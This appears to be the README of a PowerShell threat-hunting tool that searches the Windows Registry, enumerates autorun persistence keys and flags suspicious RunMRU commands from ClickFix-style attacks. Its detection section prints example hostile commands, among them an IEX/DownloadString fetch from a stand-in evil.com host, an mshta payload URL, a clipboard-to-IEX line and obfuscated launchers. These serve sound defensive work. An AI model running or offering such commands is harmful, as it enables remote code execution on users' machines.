![image](https://github.com/user-attachments/assets/0cd4632f-3a39-4f65-a6ee-ab154c688f78)

Comprehensive recursive search of the Windows Registry for target strings, autoruns, and RunMRU entries.

---

## 📋 Parameters

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `-Search` | String[] | @() | Array of strings to search for in registry keys, value names, and value data |
| `-Type` | String | All | Search scope: Key, Value, StringValue, BinaryValue, DWordValue, QWordValue, MultiStringValue, ExpandStringValue, or All |
| `-Hive` | String | All | Registry hive filter: HKLM, HKCU, HKCR, HKU, HKCC, or All |
| `-Path` | String[] | @() | Array of registry paths to limit search scope (supports wildcards and multiple formats) |
| `-RunKeys` | Switch | False | Retrieve all autorun registry locations (default mode when no Search specified) |
| `-RunMRU` | Switch | False | Retrieve all Run MRU entries for all users with ClickFix attack detection |
| `-LoadHives` | Switch | False | Load unloaded user registry hives (requires administrator privileges, cleared on reboot) |
| `-PassThru` | Switch | False | Return PowerShell objects instead of console output |
| `-OutputCSV` | String | "" | Export to CSV (file path or directory for auto-generated filename) |
| `-Quiet` | Switch | False | Suppress console output (errors and warnings still shown) |

---

## 🚀 Quick Examples

#### Enumerate all autorun locations (default mode):
```powershell
Hunt-Registry
```

#### Retrieve Run MRU entries (ClickFix detection):
```powershell
Hunt-Registry -RunMRU
```

#### Load unloaded user profiles:
```powershell
Hunt-Registry -Search "evil.exe" -LoadHives 
```

#### Search for suspicious strings:
```powershell
Hunt-Registry -Search "malware","backdoor"
```

#### Export autorun locations to CSV:
```powershell
Hunt-Registry -RunKeys -OutputCSV "C:\Reports\"
```

#### Search specific hive with filtering:
```powershell
Hunt-Registry -Search "powershell.exe" -Hive HKLM -Type StringValue 
```

#### Search with scoped path for performance:
```powershell
Hunt-Registry -Search "evil.exe" -Path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run"
```

#### Search with wildcard paths:
```powershell
Hunt-Registry -Search "*.exe" -Path "Software\Microsoft\Windows\*\Run*" -Hive HKLM
```

---

## ⚡ Key Features

### 🔍 Registry Analysis
- **Unloaded Hive Mounting**: Temporary mount/dismount of NTUSER.DAT files with ```-LoadHives```
- **Deep Search**: Recursive search across keys, value names, and value data
- **Path Scoping**: Limit search to specific registry paths for significant performance improvements
- **Type-Specific Filtering**: Search by value type (String, Binary, DWord, QWord, MultiString)
- **Multi-Pattern Search**: Array-based search with wildcard support
- **Hive Filtering**: Target specific registry hives or search all

### 📊 Output Formats
- **Console Display**: Color-coded output with organized field display
- **PowerShell Objects**: Structured objects via -PassThru for pipeline processing
- **CSV Export**: Excel-compatible CSV with formula injection prevention
- **PowerShell Objects**: Return results in standard PowerShell object format for pipeline usage

---

## 📌 Requirements


**PowerShell Version**: 5.0+  
**Administrator**: Required for LoadHives mode, recommended for complete enumeration
  
---

## 📊 Output Data

### Default Console Display
```
----------------------------------------
Hive             : HKEY_LOCAL_MACHINE
Key Path         : SOFTWARE\Microsoft\Windows\CurrentVersion\Run
Value Name       : MalwareStartup
Value Type       : String
Value Data       : C:\Temp\malware.exe
Last Write Time  : 2024-12-01 14:30:22
```

### PowerShell Object Properties (7 fields)
```powershell
Hostname, Hive, KeyPath, ValueName, ValueType, ValueData, LastWriteTime
```

### RunMRU Console Display
```
----------------------------------------
User             : DOMAIN\jdoe
Order            : 1 (Key: a)
Command          : powershell.exe -enc SGVsbG8gV29ybGQ=
SUSPICIOUS       : Base64 Encoded Command; PowerShell Hidden/Bypass
```

### RunMRU Object Properties (8 fields)
```powershell
Hostname, User, SID, Order, Key, Command, SuspiciousIndicators, KeyPath
```

### CSV Export Fields
All 7 properties exported with Excel-compatible sanitization:
- Formula injection protection (escapes `=`, `@`, `+`, `-`)
- Cell limit truncation (32,767 character Excel limit)
- Control character removal
- Auto-generated filenames: `Hunt-Registry_Results_YYYYMMDD_HHmmss.csv`

---

## 🔄 Operation Modes

### RunKeys Mode (Default)

**Command**: `Hunt-Registry` or `Hunt-Registry -RunKeys`

**Behavior**:
- Enumerates all autorun registry locations
- Covers 19 common persistence keys
- Searches all hives (HKLM, HKU, etc.)
- Default mode when no Search parameter provided

**Autorun Locations Covered**:
- `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\RunServices`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\RunEx`
- `SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run`
- `SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce`
- `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\*\Run`
- `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\*\RunOnce`
- `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\System`
- `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit`
- `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\ShellServiceObjectDelayLoad`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SharedTaskScheduler`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellExecuteHooks`
- `SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellIconOverlayIdentifiers`
- `SOFTWARE\Microsoft\Active Setup\Installed Components`

---

### Search Mode

**Command**: `Hunt-Registry -Search "pattern"`

**Behavior**:
- Searches registry keys, value names, and value data
- Supports wildcard patterns
- Filters by value type if specified
- Searches specified hive(s)
- Can be scoped to specific paths with `-Path` parameter

**Search Scope Options**:
- **Key**: Search only registry key paths
- **Value**: Search all value names (any type)
- **StringValue**: Search only string value names/data
- **BinaryValue**: Search only binary value names/data
- **DWordValue**: Search only DWord value names/data
- **QWordValue**: Search only QWord value names/data
- **MultiStringValue**: Search only MultiString value names/data
- **ExpandStringValue**: Search only ExpandString value names/data
- **All**: Search keys, value names, and value data (default)


---

### RunMRU Mode

**Command**: `Hunt-Registry -RunMRU`

**Behavior**:
- Enumerates Run MRU entries for all user profiles
- Analyzes commands for suspicious patterns (ClickFix detection)
- Displays entries in Most Recently Used order
- Highlights suspicious commands in red

**ClickFix Detection Indicators**:
- **Base64 Encoded Command**: Detects `-enc`, `-encodedcommand` with Base64 strings
- **PowerShell Hidden/Bypass**: Identifies hidden windows and execution policy bypasses
- **Contains URL**: Flags HTTP/HTTPS/FTP URLs in commands
- **LOLBin Detected**: Identifies mshta, rundll32, regsvr32, wscript, cscript, msiexec
- **Remote Execution Pattern**: Detects IEX, Invoke-Expression, DownloadString patterns
- **Clipboard Access**: Flags Get-Clipboard and clipboard API usage
- **Obfuscation Detected**: Identifies unusual character patterns and obfuscation techniques

**Run MRU Registry Location**:
- `HKEY_USERS\<SID>\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`
- Covers all user SIDs including currently loaded and unloaded profiles

**Example Output**:
```powershell
[RESULTS] Found 15 Run MRU entries

----------------------------------------
User             : DESKTOP-PC\john
Order            : 1 (Key: a)
Command          : cmd.exe /c notepad.exe

----------------------------------------
User             : DESKTOP-PC\john
Order            : 2 (Key: b)
Command          : powershell.exe -w hidden -enc SGVsbG8=
SUSPICIOUS       : Base64 Encoded Command; PowerShell Hidden/Bypass
```
---

## 🔧 Features

### Path-Scoped Searching (RECOMMENDED)

Hunt-Registry supports targeted searches with the `-Path` parameter for significant performance improvements:

**Path Format Support**:
- PowerShell format: `HKLM:\Software\Microsoft\Windows`
- Registry format: `Registry::HKEY_LOCAL_MACHINE\Software\Microsoft`
- Relative format: `Software\Microsoft\Windows` (combined with `-Hive` parameter)

**Wildcard Support**:
- Path expansion with wildcards: `HKLM:\Software\*\Run*`
- Multiple paths accepted as arrays

**Examples**:
```powershell
# Search specific path
Hunt-Registry -Search "evil" -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"

# Multiple paths with wildcards
Hunt-Registry -Search "malware" -Path "HKLM:\Software\*\Run","HKCU:\Software\*\Run"

# Relative path with hive filter
Hunt-Registry -Search "backdoor" -Path "Software\Microsoft\Windows" -Hive HKLM
```

### Unloaded Hive Mounting

Hunt-Registry can temporarily mount unloaded user registry hives (NTUSER.DAT) for comprehensive analysis:

**Process**:
1. Enumerates user profiles from ProfileList registry key
2. Identifies unloaded profiles (no active HKU entry)
3. Mounts NTUSER.DAT to temporary HKU location (TEMP_DFIR_*)
4. Performs search or enumeration
5. Automatically dismounts hives on completion

**Requirements**:
- Administrator privileges
- Read access to user profile directories
- Available registry mount points

**Example**:
```powershell
Hunt-Registry -LoadHives -Search "persistence"
```

### Binary Data Handling

Binary registry values are converted to hexadecimal for display and searching:

**Display Format**:
- First 32 bytes shown as space-separated hex
- Example: `4D 5A 90 00 03 00 00 00...`
- Truncation indicator for larger values

**Search Behavior**:
- First 1000 bytes converted to hex string
- Searchable with hex patterns
- Example: `-Search "4D5A"` finds PE headers

### Value Type Detection

Automatic identification and classification of registry value types:

**Detected Types**:
- String (REG_SZ)
- MultiString (REG_MULTI_SZ)
- DWord (REG_DWORD)
- QWord (REG_QWORD)
- Binary (REG_BINARY)
- ExpandString (REG_EXPAND_SZ)

**Type Filtering**:
```powershell
# Find only string values
Hunt-Registry -Search "*.exe" -Type StringValue

# Find only DWord values
Hunt-Registry -Search "*" -Type DWordValue -Hive HKLM
```

---

## 🛠️ Technical Details

### Hive Coverage

**HKEY_LOCAL_MACHINE (HKLM)**:
- System-wide settings and software
- Services and drivers
- System autorun locations

**HKEY_CURRENT_USER (HKCU)**:
- Current user settings
- User-specific autorun locations

**HKEY_USERS (HKU)**:
- All loaded user profiles
- Unloaded profiles with -LoadHives

**HKEY_CLASSES_ROOT (HKCR)**:
- File associations
- COM object registrations

**HKEY_CURRENT_CONFIG (HKCC)**:
- Current hardware profile


## 🔍 ClickFix Attack Detection

Hunt-Registry's RunMRU mode includes comprehensive detection for ClickFix and similar social engineering attacks that trick users into running malicious commands via the Win+R dialog.

### Detection Patterns

**Base64 Encoded Commands**:
- Pattern: `-enc`, `-encodedcommand` with Base64 strings (20+ characters)
- Example: `powershell -enc SGVsbG8gV29ybGQ=`

**PowerShell Hidden/Bypass**:
- Pattern: Hidden windows (`-w hidden`, `-windowstyle hidden`)
- Pattern: Profile/policy bypasses (`-nop`, `-ep bypass`)
- Example: `powershell -w hidden -nop -c "malicious code"`

**URL Downloads**:
- Pattern: HTTP/HTTPS/FTP URLs in command strings
- Example: `mshta http://malicious.com/payload.hta`

**LOLBin Usage**:
- Pattern: Living-off-the-land binaries (mshta, rundll32, regsvr32, wscript, cscript, msiexec)
- Example: `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication"`

**Remote Execution**:
- Pattern: IEX, Invoke-Expression, Invoke-WebRequest, DownloadString
- Example: `powershell IEX(New-Object Net.WebClient).DownloadString('http://evil.com')`

**Clipboard Access**:
- Pattern: Get-Clipboard, [Windows.Forms.Clipboard], clip.exe
- Example: `powershell -c "Get-Clipboard | IEX"`

**Obfuscation**:
- Pattern: Excessive backticks/carets, variable expansion, environment variable chaining
- Example: `pow^er^she^ll -c "$env:temp\mal.exe"`

---

## 📝 Notes

- Default mode is RunKeys when no Search parameter provided
- Search is case-insensitive with wildcard support
- LoadHives mode requires administrator privileges
- Mounted hives automatically dismounted on completion
- Binary values displayed as hex (first 32 bytes)
- MultiString values displayed as semicolon-separated
- Progress tracking suppressed in Quiet mode
- CSV export includes all fields regardless of display mode
- PassThru objects always include all properties
- Hive mounting uses TEMP_DFIR_* naming convention
- Path parameter significantly improves search performance
- LastWriteTime uses .NET Registry API with reflection
- Duplicate results prevented through match tracking
- RunMRU mode enumerates all user profiles via HKU registry hive
- RunMRU entries preserve MRU order (most recent first)
- RunMRU mode resolves SIDs to usernames when possible